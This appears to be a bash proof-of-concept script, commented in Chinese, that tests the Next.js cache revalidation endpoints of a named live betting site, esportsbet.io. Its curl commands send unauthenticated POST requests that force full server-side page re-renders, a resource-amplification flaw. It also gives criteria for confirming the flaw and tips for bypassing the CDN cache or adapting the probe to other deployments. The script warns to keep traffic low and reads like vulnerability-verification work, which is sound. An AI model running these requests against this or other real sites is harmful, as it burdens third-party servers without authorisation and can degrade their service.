#!/usr/bin/env bash
# esportsbet.io（Next.js 13.5.11 pages router, trailingSlash=true）ISR 按需重验证接口无鉴权
# 三个入口（均仅 POST 可达，路径必须带结尾斜杠）：
#   /api/revalidate/homepage/
#   /api/revalidate-news/breaking/   业务参数: sports, region
#   /api/revalidate-stats/fixture/   同样无 secret 门
# 危害：每条约 87B 的请求可强制源站整页 SSR 重渲染（首页 ~376KB），放大式资源消耗/缓存抖动；
#      未观察到重验证成功 → 不支持缓存投毒/内容注入的结论（负面边界，别越界宣称）。
# ⚠ 有真实资源消耗副作用，验证限速小流量，勿持续打。

T="${1:-https://esportsbet.io}"

echo "== [1] homepage：无任何凭据 POST，直接进入重验证逻辑"
curl -sk --noproxy '*' -X POST "$T/api/revalidate/homepage/" -i
# 预期: HTTP/2 500 {"message":"Error revalidating","error":"Failed to revalidate /: Invalid response 200"}
# ← error 是 Next.js res.revalidate 内部校验原文：内部回源渲染已发出，
#   仅因 CloudFront 未透传 x-nextjs-cache: REVALIDATED 而判失败；关键是没有 401/403。

echo "== [2] revalidate-news：参数门通过后直接执行重验证并抛错"
curl -sk --noproxy '*' -X POST "$T/api/revalidate-news/breaking/" \
  -H 'Content-Type: application/json' -d '{"sports":"csgo","region":"eu"}'; echo
# 预期: 500 {"message":"Error revalidating","error":{}}  ← Error 被 JSON 序列化为 {}，仍无鉴权层

echo "== [3] 阴性对照：缺业务参数 → 400（证明只有参数校验分支，不存在 secret 校验分支）"
curl -sk --noproxy '*' -X POST "$T/api/revalidate-news/breaking/" \
  -H 'Content-Type: application/json' -d '{}'; echo
# 预期: 400 {"message":"Sports and region parameters are required"}
# 若缺参数返回 401/403 才说明存在 secret 门——本目标不存在。

echo "== [4] 方法对照：GET → 405（接口在线且仅 POST 可达）"
curl -sk --noproxy '*' "$T/api/revalidate/homepage/"; echo
# 预期: 405 {"message":"Method Not Allowed"}

echo "== 判定成立判据（全部满足）"
echo "  A) 无任何 Cookie/Token/Referer 的 POST 进入重验证逻辑（500 回显 Next.js 内部错误而非 401/403）"
echo "  B) 缺业务参数只报 400 参数错误 → 无 secret 分支"
echo "  C) 500 的 error 文本为 Next.js res.revalidate 原文 → 服务端确实对目标路径发起了 revalidate"

echo "== 失败常见原因"
echo "  - 路径没带结尾斜杠 → trailingSlash=true，/api/revalidate/homepage 会被 308 重定向，补斜杠或加 -L"
echo "  - 返回 404 → 该站点未部署此自定义 revalidate 路由，需另行枚举 /api/revalidate-* 路径"
echo "  - 返回 401/403 → 该部署加了 secret 校验（Next.js 官方 x-Revalidate-Token 写法），本条不适用"
echo "  - CloudFront 缓存了 500 → 加随机 query（?_=$(date +%s)）穿缓存"